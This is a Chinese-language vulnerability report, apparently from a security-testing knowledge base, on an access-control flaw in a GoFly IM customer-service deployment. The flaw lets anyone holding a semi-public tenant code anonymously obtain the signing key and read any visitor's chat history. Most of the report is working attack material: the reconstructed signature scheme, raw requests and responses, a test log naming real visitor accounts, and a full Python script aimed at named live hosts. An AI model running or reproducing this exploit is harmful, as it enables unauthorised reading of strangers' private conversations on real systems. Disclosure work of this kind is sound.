# GoFly IM（988 品牌租户）— /v1/visitor/message_channel_sync 不绑定访客身份

## 一句话

访客 HTTP 面只用**租户级 telnetKey** 验签，业务对象完全由请求体决定：
拿到 goflyCode → 匿名换 telnetKey → 凭 **channelId** 读任意访客的整段客服会话。

- 签名算法与 Anskefu（kb#9219）同源，sign.py 直接复用；本文只写"988 线路实测成立"的那条链。
- 相关但不同：kb#9219 的落点是"铸造访客会话 + 拿企业级 key（signature 面）"，
  本文落点是 **message_channel_sync 按 channelId 跨访客读正文（访问控制面）**。

## 前置条件

1. 目标租户的 32 位 hex `goflyCode`（= 请求头 `x-t-id`）。来源：前端 bundle / `app.config.js` /
   flagd 下发 / 客服入口 `?code=<32hex>` 链接。属半公开配置，不算漏洞本身。
2. 无需账号、Cookie、`visitorToken`、`Authorization`。
3. 执行机若挂系统代理，用 `requests.Session().trust_env=False` 或 `curl --noproxy '*'`，
   否则会拿到代理页 HTML / 假 200。
4. 一个已知的客服 IM 主机（988 线路为多主机同后端，任取其一）。

## 签名（同源 SDK 还原）

```
k(SIGN_TELNET) = md5_hex(goflyCode)          # 仅 /v1/visitor/start
k(SIGN_KEY)    = enterpriseInfo.key          # = 租户 telnetKey，start 响应下发；其余业务接口

待签参数 = body ∪ {appid: goflyCode, nonce_str: 6位随机, time_stamp: <epoch>}
s = 按 key 字典序 join('&', 'k=v')
    对象/数组 -> 紧凑 JSON.stringify（无空格）
    null/undefined -> 生成空段后被剔除；0 / '' / false 按 JS 字符串化保留
X-Signature = md5_hex(k + s + k)

请求头：
  x-t-id: <goflyCode>
  X-Nonce: <6位随机>
  X-Signature: <上式计算>
  X-Timestamp: <epoch>          # 秒/毫秒按目标 SDK 取；本 988 线路头里为毫秒
  X-Sdk-Version: v2
  Content-Type: application/json
```

签名类型按路径分派：

| path | 类型 | key |
|---|---|---|
| `/v1/visitor/start` | SIGN_TELNET | `md5_hex(goflyCode)` |
| `/v1/server_time`、`/v1/common/{img,file}/upload` | UN_SIGN | 不需要 |
| 其余（含 conversation_history / message_channel_sync） | SIGN_KEY | `enterpriseInfo.key` |

## 复现步骤

### 1) 匿名换租户 telnetKey + 拿目标 visitorId

```
POST /v1/visitor/start HTTP/1.1
Host: <IM_HOST>
Content-Type: application/json
x-t-id: <goflyCode>
X-Timestamp: <epoch>
X-Nonce: <rand>
X-Sdk-Version: v2
X-Signature: md5_hex( md5(goflyCode) + sorted(k=v) + md5(goflyCode) )

{"identifier":"<目标访客账号标识>"}
```

```
HTTP/1.1 200
{"code":0,"data":{
  "visitorId":"Vdbi8g2b2lvls73bchuj0",
  "enterpriseInfo":{"code":"<goflyCode>","name":"<租户名>","key":"<REDACTED telnetKey>"}
}}
```

判据：`code=0` 且 `enterpriseInfo.key` 非空 ⇒ 匿名取得租户级签名密钥（后续业务接口的万能 key），
同时拿到任意 `identifier` 对应的 `visitorId`。

### 2) 按 visitorId 列该访客的会话，取 channelId

```
POST /v1/visitor/conversation_history HTTP/1.1
Host: <IM_HOST>
Content-Type: application/json
x-t-id: <goflyCode>
X-Signature: <以 telnetKey 为 SIGN_KEY 的同一算法>
X-Nonce / X-Timestamp / X-Sdk-Version: v2

{"page":1,"visitorId":"Vdbi8g2b2lvls73bchuj0"}
```

```
HTTP/1.1 200
{"code":0,"data":{"total":1,"data":[
  {"channelId":"01a1b217e44f7086908731d725b203ff","client_msg_num":0,"agent_msg_num":0}
]}}
```

判据：`visitorId` 完全由请求体指定，服务端不校验其归属 ⇒ 会话列表 IDOR。

### 3) 核心：仅凭 channelId 读整段会话（零访客身份）

```
POST /v1/visitor/message_channel_sync HTTP/1.1
Host: <IM_HOST>
Content-Type: application/json
x-t-id: <goflyCode>
X-Signature: <以 telnetKey 为 SIGN_KEY>
X-Nonce / X-Timestamp / X-Sdk-Version: v2

{"channel_id":"01a1b217e44f7086908731d725b203ff"}
```

```
HTTP/1.1 200
{"code":0,"data":{"messages":[
  {"message_seq":1,"from_uid":"____system","payload":"eyJ0eXBlIjogMTAwMCwgImNvbnRlbnQiOiAi6aG+5a6i5Li75Yqo5Y+R6LW35a+56K+dIiwgImFzc2lnbmVlIjogIjxBR0VOVF9JRD4ifQ=="},
  ...
]}}
```

`payload` 为 base64 明文 JSON，解码示例：

```json
{"type":1000,"content":"顾客主动发起对话","assignee":"<agentId>"}
```

**这一步不需要第 1 步的 visitorId、不需要 visitorToken** —— 只有 `telnetKey + channelId` 即可，
说明访问控制只做到"租户"粒度，未做到"访客"粒度。

### 4) 阴性对照（必做，排除假 200）

| 对照 | 请求 | 预期回显 | 含义 |
|---|---|---|---|
| A | `channel_id="conversation:01a1b217...b203ff"` | `{"code":11008,"msg":"会话不存在"}` | 前缀格式错，不是会话被删 |
| B | `channel_id="ffffffffffffffffffffffffffffffff"` | `{"code":11008,"msg":"会话不存在"}` | 不存在 |
| C | 签名 key 换成 `md5(goflyCode)`（而非 telnetKey） | `{"code":10001,"msg":"签名验证失败"}` | 服务端真实验签 |
| D | 缺 `X-Signature` | `{"code":10001,"msg":"签名参数为空"}` | 排除统一伪造响应 |

三者文案不同 ⇒ `code=0 + messages` 是真数据，不是应用层兜底/网关伪造。

## 实测记录（task#36 / finding 713，脱敏）

| # | 动作 | 结果 |
|---|---|---|
| 1 | `POST /v1/visitor/start {"identifier":"abc888"}`（仅 goflyCode 签名） | 200 `code=0`，下发 visitorId 与 `enterpriseInfo.key` |
| 2 | `conversation_history {"page":1,"visitorId":"<vid>"}` | 200 `code=0`，total=1，返回 channelId |
| 3 | `message_channel_sync {"channel_id":"01a1b217…b203ff"}` | 200 `code=0`，返回整段 messages |
| 4 | 另一支**只调 sync、不调 start** 的脚本，打 4 个真实频道 | 全部 200 `code=0`，5/5/5/6 条 |
| 5 | 对比会话归属 | abc888 / xiaofeng / abc111 / xiaowu2199 四个真实访客账号，各 1 条会话，共 21 条消息（创建于 2026-11-06） |
| 6 | 对照 A/B/C | 11008 / 11008 / 10001（见表） |
| 7 | PII 量化 | 解码 21 条：手机号 0、证件/银行卡 0、链上收款地址 0、明文口令 0（全为系统欢迎/坐席问候/评价邀请/超时结束）⇒ medium |

同一路径在 `valuation.karhnv.com` / `equity.kakongk.com` / `liability.kaoolw.com` /
`keystore.ueingc.com` 等同一批 988 线路主机同样可用。

## 复现脚本（参考实现）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""988 品牌 GoFly IM：仅凭 goflyCode 匿名读他人客服会话（start -> history -> message_channel_sync）"""
import hashlib, json, random, sys, time
import requests

HOST = sys.argv[1] if len(sys.argv) > 1 else "https://<IM_HOST>"
CODE = "<goflyCode 32hex>"          # 半公开配置，实际由前端 bundle 取得
TS_MS = True                        # 本线路头里 X-Timestamp 为毫秒；若 10001 先试 False

def md5(s):
    return hashlib.md5(s.encode()).hexdigest()

def hdrs(path, body, key):
    b = dict(body or {})
    nonce = str(random.randint(100000, 999999))
    ts = int(time.time() * 1000) if TS_MS else int(time.time())
    b["appid"] = CODE
    b["nonce_str"] = nonce
    b["time_stamp"] = ts // 1000 if TS_MS else ts   # 参与排序的值与 SDK 对齐后再签
    s = "&".join("%s=%s" % (k, json.dumps(b[k], separators=(",", ":"), ensure_ascii=False)
                            if isinstance(b[k], (dict, list)) else b[k])
                 for k in sorted(b) if b[k] not in (None, ""))
    sig = md5(key + s + key)
    return {"x-t-id": CODE, "X-Nonce": nonce, "X-Timestamp": str(ts),
            "X-Sdk-Version": "v2", "X-Signature": sig,
            "Content-Type": "application/json"}, s

def post(path, body, key):
    h, s = hdrs(path, body, key)
    r = requests.post(HOST + path, data=json.dumps(body).encode(), headers=h,
                      timeout=25, verify=False)
    return r.status_code, r.text

s = requests.Session()
s.trust_env = False            # 关键：别让系统代理造出假 200

# 1) SIGN_TELNET：换 telnetKey + 目标 visitorId
st, txt = post("/v1/visitor/start", {"identifier": "abc888"}, md5(CODE))
print("[start]", st, txt[:400])
key = json.loads(txt)["data"]["enterpriseInfo"]["key"]
vid = json.loads(txt)["data"]["visitorId"]

# 2) SIGN_KEY：列该访客的会话（visitorId 由请求体决定，不校验归属）
st, txt = post("/v1/visitor/conversation_history", {"page": 1, "visitorId": vid}, key)
print("[history]", st, txt[:400])
chans = [c["channelId"] for c in json.loads(txt)["data"]["data"]]

# 3) 核心：仅凭 channelId 读整段（不需要 visitorToken）
for ch in chans:
    st, txt = post("/v1/visitor/message_channel_sync", {"channel_id": ch}, key)
    print("[sync]", ch, st, txt[:300])
    for m in json.loads(txt)["data"]["messages"]:
        import base64
        print("   ", base64.b64decode(m["payload"]).decode("utf-8", "replace"))
```

## 影响边界 / 定级依据

- 可达面：同一租户下**任意访客**的客服会话正文（含坐席 agentId 与客户原话）。
- 泄露通道：拿到一个 channelId 即可读全量；channelId 可从 conversation_history（按 vid）、
  客服端接口、消息通知链等处获得。
- 本次样本 PII=0（21 条均为系统文案）⇒ medium；若抽样出现手机号/证件/收款地址/口令，
  应上调至 high，并按"非预期获取全站访客客服记录"写报告。
- 与 kb#9219 的关系：签名层完全同源，那边已覆盖 start + conversation_history 的存在性 oracle；
  本条新增的是 **message_channel_sync 的 channelId→正文 绕过**，两条互补使用。